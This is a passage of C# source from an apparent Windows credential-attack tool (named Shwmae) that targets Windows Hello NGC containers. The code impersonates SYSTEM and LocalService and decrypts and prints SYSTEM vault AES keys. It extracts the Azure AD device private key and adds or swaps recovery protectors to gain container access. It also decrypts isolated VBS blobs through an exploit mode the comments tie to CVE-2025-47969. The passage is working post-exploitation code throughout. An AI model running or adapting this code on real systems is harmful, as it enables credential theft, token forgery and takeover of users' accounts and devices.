                            targetContext, ProtectorType.Recovery);
                } finally {
                    try {
                        recoveryOptions.NgcIsoClient.s_NgcIsoCloseContainer(ref targetContext);
                    } catch {
                    }
                }
            }

            if (result < 0) {
                Console.WriteLine($"[!] NgcIso AddProtector(Recovery) failed with 0x{result:x8}");
                return;
            }
            if (blob == null || blobLength <= 0 || blobLength > blob.Length) {
                Console.WriteLine("[!] NgcIso AddProtector(Recovery) returned an invalid recovery blob");
                return;
            }

            if (blobLength != blob.Length) {
                var trimmedBlob = new byte[blobLength];
                Buffer.BlockCopy(blob, 0, trimmedBlob, 0, blobLength);
                blob = trimmedBlob;
            }

            var recoveryJson = new RecoveryBlobBundle(blob, recoveryStore).Encode();
            Console.WriteLine("[+] Recovery protector added");
            if (!string.IsNullOrWhiteSpace(recoveryOptions.RecoveryFile)) {
                var outputPath = Path.GetFullPath(recoveryOptions.RecoveryFile);
                try {
                    using (var stream = new FileStream(outputPath, FileMode.CreateNew,
                        FileAccess.Write, FileShare.None))
                    using (var writer = new StreamWriter(stream, new UTF8Encoding(false))) {
                        writer.Write(recoveryJson);
                    }
                    Console.WriteLine($"[+] Recovery JSON written to {outputPath}");
                    Console.WriteLine("[=] Use --recovery-file with this file to authenticate the container");
                } catch (Exception exception) {
                    Console.WriteLine($"[!] Failed to write recovery JSON to {outputPath}: {exception.Message}");
                    Console.WriteLine("[+] Recovery JSON:");
                    Console.WriteLine(recoveryJson);
                }
            } else {
                Console.WriteLine("[+] Recovery JSON:");
                Console.WriteLine(recoveryJson);
                Console.WriteLine("[=] Use this JSON with --recovery-blob, or use --recovery-file when adding to save it directly");
            }
        }

        static void ExerciseRecoveryWithTickets(NgcIsoClientTpmSupport client,
            Guid containerId, long cacheTicket, long duplicatedTransactionTicket) {
            if (client == null)
                throw new InvalidOperationException("The live NgcIso client is unavailable");

            Console.WriteLine($"[=] Temporarily replacing the NgcIso recovery protector " +
                $"for container {containerId} using cache ticket " +
                $"0x{unchecked((ulong)cacheTicket):X16} and duplicated transaction " +
                $"ticket 0x{unchecked((ulong)duplicatedTransactionTicket):X16}");

            // Remove/import operate on this NgcIso instance only. The VTL0
            // Protectors.json remains untouched, so restarting NgcCtnrSvc is
            // the final recovery path if an in-memory rollback cannot complete.
            NtCoreLib.Ndr.Marshal.NdrContextHandle targetContext = default;
            byte[] originalStore = null;
            bool originalRemoved = false;
            bool temporaryAdded = false;
            string recoveryJson = null;
            Exception operationError = null;
            Exception restorationError = null;

            using (var impersonation = Utils.Impersonate("LocalService")) {
                if (impersonation == null)
                    throw new InvalidOperationException(
                        "Failed to impersonate LocalService; run Shwmae from an elevated prompt");

                var result = client.s_NgcIsoOpenContainer(containerId, out targetContext);
                if (result < 0)
                    throw new InvalidOperationException(
                        $"NgcIso OpenContainer failed with 0x{result:x8}");

                try {
                    try {
                        originalStore = ExportProtectorStore(client, targetContext,
                            ProtectorType.Recovery);

                        result = client.RemoveProtector(targetContext,
                            new NtCoreLib.Ndr.Marshal.NdrEnum16(
                                (short)ProtectorType.Recovery));
                        if (result < 0)
                            throw new InvalidOperationException(
                                $"NgcIso RemoveProtector(Recovery) failed with 0x{result:x8}");
                        originalRemoved = true;

                        result = client.s_NgcIsoAddProtector(targetContext,
                            new NtCoreLib.Ndr.Marshal.NdrEnum16(
                                (short)ProtectorType.Recovery),
                            cacheTicket,
                            duplicatedTransactionTicket,
                            0,
                            Array.Empty<byte>(),
                            out var blobLength,
                            out var blob);
                        if (result < 0)
                            throw new InvalidOperationException(
                                $"NgcIso AddProtector(Recovery) failed with 0x{result:x8}");
                        temporaryAdded = true;

                        if (blob == null || blobLength <= 0 || blobLength > blob.Length)
                            throw new InvalidDataException(
                                "NgcIso AddProtector(Recovery) returned an invalid recovery blob");
                        if (blobLength != blob.Length) {
                            var trimmedBlob = new byte[blobLength];
                            Buffer.BlockCopy(blob, 0, trimmedBlob, 0, blobLength);
                            blob = trimmedBlob;
                        }

                        var temporaryStore = ExportProtectorStore(client, targetContext,
                            ProtectorType.Recovery);
                        recoveryJson = new RecoveryBlobBundle(blob, temporaryStore).Encode();
                    } catch (Exception exception) {
                        operationError = exception;
                    } finally {
                        if (originalRemoved) {
                            Exception removeTemporaryError = null;
                            if (temporaryAdded) {
                                result = client.RemoveProtector(targetContext,
                                    new NtCoreLib.Ndr.Marshal.NdrEnum16(
                                        (short)ProtectorType.Recovery));
                                if (result < 0) {
                                    removeTemporaryError = new InvalidOperationException(
                                        $"NgcIso could not remove the temporary recovery protector: 0x{result:x8}");
                                }
                            }

                            try {
                                ImportProtectorStore(client, targetContext,
                                    ProtectorType.Recovery, originalStore);
                            } catch (Exception exception) {
                                restorationError = exception;
                            }
                            if (restorationError == null)
                                restorationError = removeTemporaryError;
                        }
                    }
                } finally {
                    try {
                        client.s_NgcIsoCloseContainer(ref targetContext);
                    } catch {
                    }
                }
            }

            if (restorationError != null)
                throw new InvalidOperationException(
                    "Failed to restore the original NgcIso recovery protector. " +
                    "The on-disk protector was not changed; restart NgcCtnrSvc to reload it.",
                    restorationError);
            if (operationError != null)
                throw new InvalidOperationException(
                    "The temporary recovery-protector exercise failed.", operationError);

            Console.WriteLine("[+] Temporary recovery JSON:");
            Console.WriteLine(recoveryJson);
            Console.WriteLine("[+] Restored the original recovery protector in NgcIso");
        }

        static byte[] ExportProtectorStore(NgcIsoClientTpmSupport client,
            NtCoreLib.Ndr.Marshal.NdrContextHandle container, ProtectorType protectorType) {
            var selector = BitConverter.GetBytes((int)protectorType);
            var result = client.OpenContainerBuffer(container,
                new NtCoreLib.Ndr.Marshal.NdrEnum16(2), selector,
                out var size, out var buffer);
            if (result < 0)
                throw new InvalidOperationException($"NgcIso ContainerOpenBuffer failed with 0x{result:x8}");
            try {
                result = client.ExportBuffer(buffer, size, out var data,
                    out var transferred, out var remaining);
                if (result < 0)
                    throw new InvalidOperationException($"NgcIso ExportData failed with 0x{result:x8}");
                if (remaining != 0)
                    throw new InvalidDataException($"NgcIso left {remaining} recovery-store bytes unexported");
                if (data == null || transferred <= 0 || transferred > data.Length)
                    throw new InvalidDataException("NgcIso returned an invalid recovery secret store");
                if (transferred == data.Length)
                    return data;
                var trimmed = new byte[transferred];
                Buffer.BlockCopy(data, 0, trimmed, 0, transferred);
                return trimmed;
            } finally {
                try {
                    client.s_NgcIsoCloseBuffer(ref buffer);
                } catch {
                }
            }
        }

        static void ImportProtectorStore(NgcIsoClientTpmSupport client,
            NtCoreLib.Ndr.Marshal.NdrContextHandle container,
            ProtectorType protectorType, byte[] store) {
            if (store == null || store.Length == 0)
                throw new ArgumentException("The protector store is empty", nameof(store));

            var result = client.s_NgcIsoCreateBuffer(store.Length, out var buffer);
            if (result < 0)
                throw new InvalidOperationException(
                    $"NgcIso CreateBuffer failed with 0x{result:x8}");
            try {
                result = client.s_NgcIsoImportData(buffer, store.Length, store, out _);
                if (result < 0)
                    throw new InvalidOperationException(
                        $"NgcIso ImportData failed with 0x{result:x8}");

                var selector = BitConverter.GetBytes((int)protectorType);
                result = client.s_NgcIsoContainerImportBuffer(container, buffer,
                    new NtCoreLib.Ndr.Marshal.NdrEnum16(2), selector.Length,
                    selector, out _);
                if (result < 0)
                    throw new InvalidOperationException(
                        $"NgcIso ContainerImportBuffer failed with 0x{result:x8}");
            } finally {
                try {
                    client.s_NgcIsoCloseBuffer(ref buffer);
                } catch {
                }
            }
        }

        private static void DecryptBlob(DecryptOptions decryptOptions, IIumDecrypt decryptor, IMasterKeyProvider keyProvider) {
           
            if(decryptor == null) {
                throw new Exception("Either VBS keys need to be provided via --vbs-lk argument or auth-mode should be set to Exploit (wont work on machines updated after June 2025)");
            }

            Console.WriteLine($"Decrypted:\n{Convert.ToBase64String(decryptor.Decrypt(Convert.FromBase64String(decryptOptions.VTL1Blob)))}");            
        }

        public static X509Certificate2 FindDeviceCert() {

            using (var joinInfo = Registry.LocalMachine.OpenSubKey(@"SYSTEM\CurrentControlSet\Control\CloudDomainJoin\JoinInfo")) {
                if (joinInfo != null) {
                    var certThumprint = joinInfo.GetSubKeyNames().FirstOrDefault();
                    X509Store store = new X509Store(StoreLocation.LocalMachine);
                    store.Open(OpenFlags.MaxAllowed);

                    foreach (var cert in store.Certificates) {
                        if (cert.Thumbprint.Equals(certThumprint, StringComparison.OrdinalIgnoreCase)) {
                            return cert;
                        }
                    }
                }

                return null;            
            }
        }

        static bool TryParseTicket(string value, out long ticket) {
            ticket = 0;
            if (string.IsNullOrWhiteSpace(value))
                return false;

            var text = value.Trim();
            var style = NumberStyles.Integer;
            if (text.StartsWith("0x", StringComparison.OrdinalIgnoreCase)) {
                text = text.Substring(2);
                style = NumberStyles.AllowHexSpecifier;
            }

            if (!ulong.TryParse(text, style, CultureInfo.InvariantCulture, out var parsed) ||
                parsed == 0) {
                return false;
            }
            ticket = unchecked((long)parsed);
            return true;
        }

        static void Run(object options) {

            BaseOptions baseOptions = (BaseOptions)options;

            if (!string.IsNullOrWhiteSpace(baseOptions.Ticket)) {
                var recoveryAdd = baseOptions is RecoveryAddOptions;
                if (!(baseOptions is SignOptions) && !(baseOptions is PrtOptions) &&
                    !(baseOptions is WebAuthnOptions) && !recoveryAdd) {
                    Console.WriteLine("[!] --ticket is supported only by sign, prt, webauthn, and recovery add");
                    return;
                }
                if (baseOptions.AuthMode == ESSAuthMode.Exploit) {
                    Console.WriteLine("[!] --ticket cannot be combined with --auth-mode Exploit");
                    return;
                }
                if (!TryParseTicket(baseOptions.Ticket, out var ticket)) {
                    Console.WriteLine("[!] Invalid ticket; use decimal or 0x-prefixed hexadecimal form");
                    return;
                }
                baseOptions.ParsedTicket = ticket;
            }

            if (baseOptions is RecoveryAddOptions recoveryAddOptions) {
                if (!string.IsNullOrWhiteSpace(recoveryAddOptions.CacheTicket)) {
                    if (!TryParseTicket(recoveryAddOptions.CacheTicket,
                        out var cacheTicket)) {
                        Console.WriteLine("[!] Invalid cache ticket; use decimal or 0x-prefixed hexadecimal form");
                        return;
                    }
                    recoveryAddOptions.ParsedCacheTicket = cacheTicket;
                }
                if (recoveryAddOptions.ParsedTicket.HasValue !=
                    recoveryAddOptions.ParsedCacheTicket.HasValue) {
                    Console.WriteLine("[!] recovery add requires both --cache-ticket and --ticket when supplying tickets");
                    return;
                }
            }

            var recoveryFileIsOutput = baseOptions is RecoveryAddOptions;
            if (!string.IsNullOrWhiteSpace(baseOptions.RecoveryFile) && !recoveryFileIsOutput) {
                if (!string.IsNullOrWhiteSpace(baseOptions.RecoveryBlob)) {
                    Console.WriteLine("[!] Specify either --recovery-blob or --recovery-file, not both");
                    return;
                }
                try {
                    var recoveryPath = Path.GetFullPath(baseOptions.RecoveryFile);
                    baseOptions.RecoveryBlob = File.ReadAllText(recoveryPath, Encoding.UTF8);
                } catch (Exception exception) {
                    Console.WriteLine($"[!] Failed to read recovery JSON: {exception.Message}");
                    return;
                }
            }

            if ((baseOptions.PIN != null || baseOptions.RecoveryToken != null) && baseOptions.SID == null && baseOptions is EnumOptions) {
                Console.WriteLine("[!] When pin or token is used the sid argument is needed to target a specific user");
                return;
            }

            if (!string.IsNullOrWhiteSpace(baseOptions.RecoveryBlob) && baseOptions.SID == null) {
                Console.WriteLine("[!] The sid argument is required when recovery JSON is supplied");
                return;
            }

            if (baseOptions.Verbose)
                verbose = true;

            IMasterKeyProvider systemKeyProvider = null;
            IMasterKeyProvider machineKeyProvider = null;
            DecryptedCredential[] decryptedVaultCreds = new DecryptedCredential[] { };
            RSACng deviceKey = null;
            X509Certificate2 deviceCert = null;
            WebAuthnHttpListener listener = null;
            if (!NtToken.EnableDebugPrivilege()) {
                Console.WriteLine("[!] Failed to enable debug privileges, many options wont work without elevation.");
            }

            if (!NtToken.EnableEffectivePrivilege(TokenPrivilegeValue.SeImpersonatePrivilege)) {
                Console.WriteLine("[!] Failed to enable impersonate privileges, many options wont work without elevation.");
            }

            if (baseOptions is PulseOptions pulseOptions) {
                Pulse(pulseOptions);
                return;
            }

            if (baseOptions is RecoveryHookOptions hookOptions) {
                CaptureHook(hookOptions);
                return;
            }
     
            var ctx = Utils.Impersonate("SYSTEM");

            if (ctx != null) {
                using (ctx) {

                    if (baseOptions.SystemDPAPI == null) {
                        systemKeyProvider = new MasterKeyProviderSystemUser();
                    } else {
                        systemKeyProvider = new MasterKeyProviderSystemUser(baseOptions.SystemDPAPI.FromHex());
                    }

                    if (baseOptions.MachineDPAPI == null) {
                        machineKeyProvider = new MasterKeyProviderLocalMachine();
                    } else {
                        machineKeyProvider = new MasterKeyProviderLocalMachine(baseOptions.MachineDPAPI.FromHex());
                    }

                    var vaultPolicy = new Policy(Path.Combine(Environment.GetFolderPath(Environment.SpecialFolder.System), @"config\systemprofile\AppData\Local\Microsoft\Vault\4BF4C442-9B8A-41A0-B380-DD4A704DDB28\Policy.vpol"));
                    var masterKey = systemKeyProvider.GetMasterKey(vaultPolicy.PolicyKey.GuidMasterKey);
                    Console.WriteLine($"[+] Decrypted SYSTEM vault policy {vaultPolicy.VaultId} key: {masterKey.Key.Hex()}");
                    vaultPolicy.Decrypt(masterKey);
                    Console.WriteLine($"[+] Decrypted vault policy: ");
                    Console.WriteLine($"  Aes128: {vaultPolicy.Aes128Key.Hex()}");
                    Console.WriteLine($"  Aes256: {vaultPolicy.Aes256Key.Hex()}");

                    decryptedVaultCreds = Credential.GetCredentials(Path.Combine(Environment.GetFolderPath(Environment.SpecialFolder.System), @"config\systemprofile\AppData\Local\Microsoft\Vault\4BF4C442-9B8A-41A0-B380-DD4A704DDB28"))
                        .Select(cred => cred.Decrypt(vaultPolicy))
                        .ToArray();

                    try {
                        deviceCert = AzureADKey.FindDeviceCert();
                        if (deviceCert != null)
                            deviceKey = deviceCert.GetRSAPrivateKey() as RSACng;
                    } catch (CryptographicException ce) {
                        Console.WriteLine($"[!] Failed to load Azure device key: {ce.Message}");
                    }

                    if (baseOptions is WebAuthnOptions webAuthnOptions) {
                        listener = new WebAuthnHttpListener(webAuthnOptions.Port);
                    }
                }
            } else {
                Console.WriteLine("[!] Failed to impersonate SYSTEM");
            }

            // Create our method of being able to decrypt IUM NgcIso blobs. You can either provide the VBS local keys
            // which need to be dumped from SecureKernel memory (via SK debugger or other means) or you can leverage
            // CVE-2025-47969
            IIumDecrypt decryptor = null;
			NgcIsoPrivateHost privateNgcIso = null;

			try {  

                if (baseOptions.VbsLocalKey.Count() > 0) {
                    decryptor = new IumDecryptLocalKey(baseOptions.VbsLocalKey);
                } else if(baseOptions.AuthMode == ESSAuthMode.Exploit &&
                    !(baseOptions is PrtOptions renewalOptions && renewalOptions.Renew)) {
                    try {
                        baseOptions.NgcIsoAbi = baseOptions.NgcIsoAbi ?? NgcIsoAbi.LoadSystem();
                        decryptor = new IumDecryptTestOracle(baseOptions.Verbose, baseOptions.NgcIsoAbi);
                    } catch (Exception exception) {
                        Console.Error.WriteLine($"[!] Test decrypt oracle unavailable: {exception.Message}");
                        return;
                    }
                }

                var needsPinProtectorAuthentication = decryptor == null &&
                    !baseOptions.ParsedTicket.HasValue &&
                    baseOptions.AuthMode == ESSAuthMode.Official &&
                    !string.IsNullOrWhiteSpace(baseOptions.PIN);
                var needsPrivateNgcIso = needsPinProtectorAuthentication &&
                    (baseOptions is SignOptions ||
                     (baseOptions is PrtOptions privatePrtOptions && !privatePrtOptions.Renew) ||
                     baseOptions is WebAuthnOptions ||
                     baseOptions is RecoveryAddOptions);
                if (needsPrivateNgcIso) {
                    baseOptions.NgcIsoAbi = baseOptions.NgcIsoAbi ?? NgcIsoAbi.LoadSystem();
                    privateNgcIso = new NgcIsoPrivateHost(baseOptions.Verbose, baseOptions.NgcIsoAbi);
                    baseOptions.NgcIsoClient = privateNgcIso.Client;
                    privateNgcIso.ImportContainers(baseOptions.ContainerPath, baseOptions);
                }

                ProcessOptions(baseOptions, machineKeyProvider, systemKeyProvider, decryptedVaultCreds, listener, deviceKey, deviceCert, decryptor);

            } finally {
				if (privateNgcIso != null) {
					baseOptions.NgcIsoClient = null;
					privateNgcIso.Dispose();
                } else {
                    try {
                        baseOptions.NgcIsoClient?.Dispose();
                    } catch {
                    }
                    baseOptions.NgcIsoClient = null;
                }
				if (decryptor is IumDecryptTestOracle testOracle) {
					testOracle.Dispose();
				}
			}
        }             
    }    
}
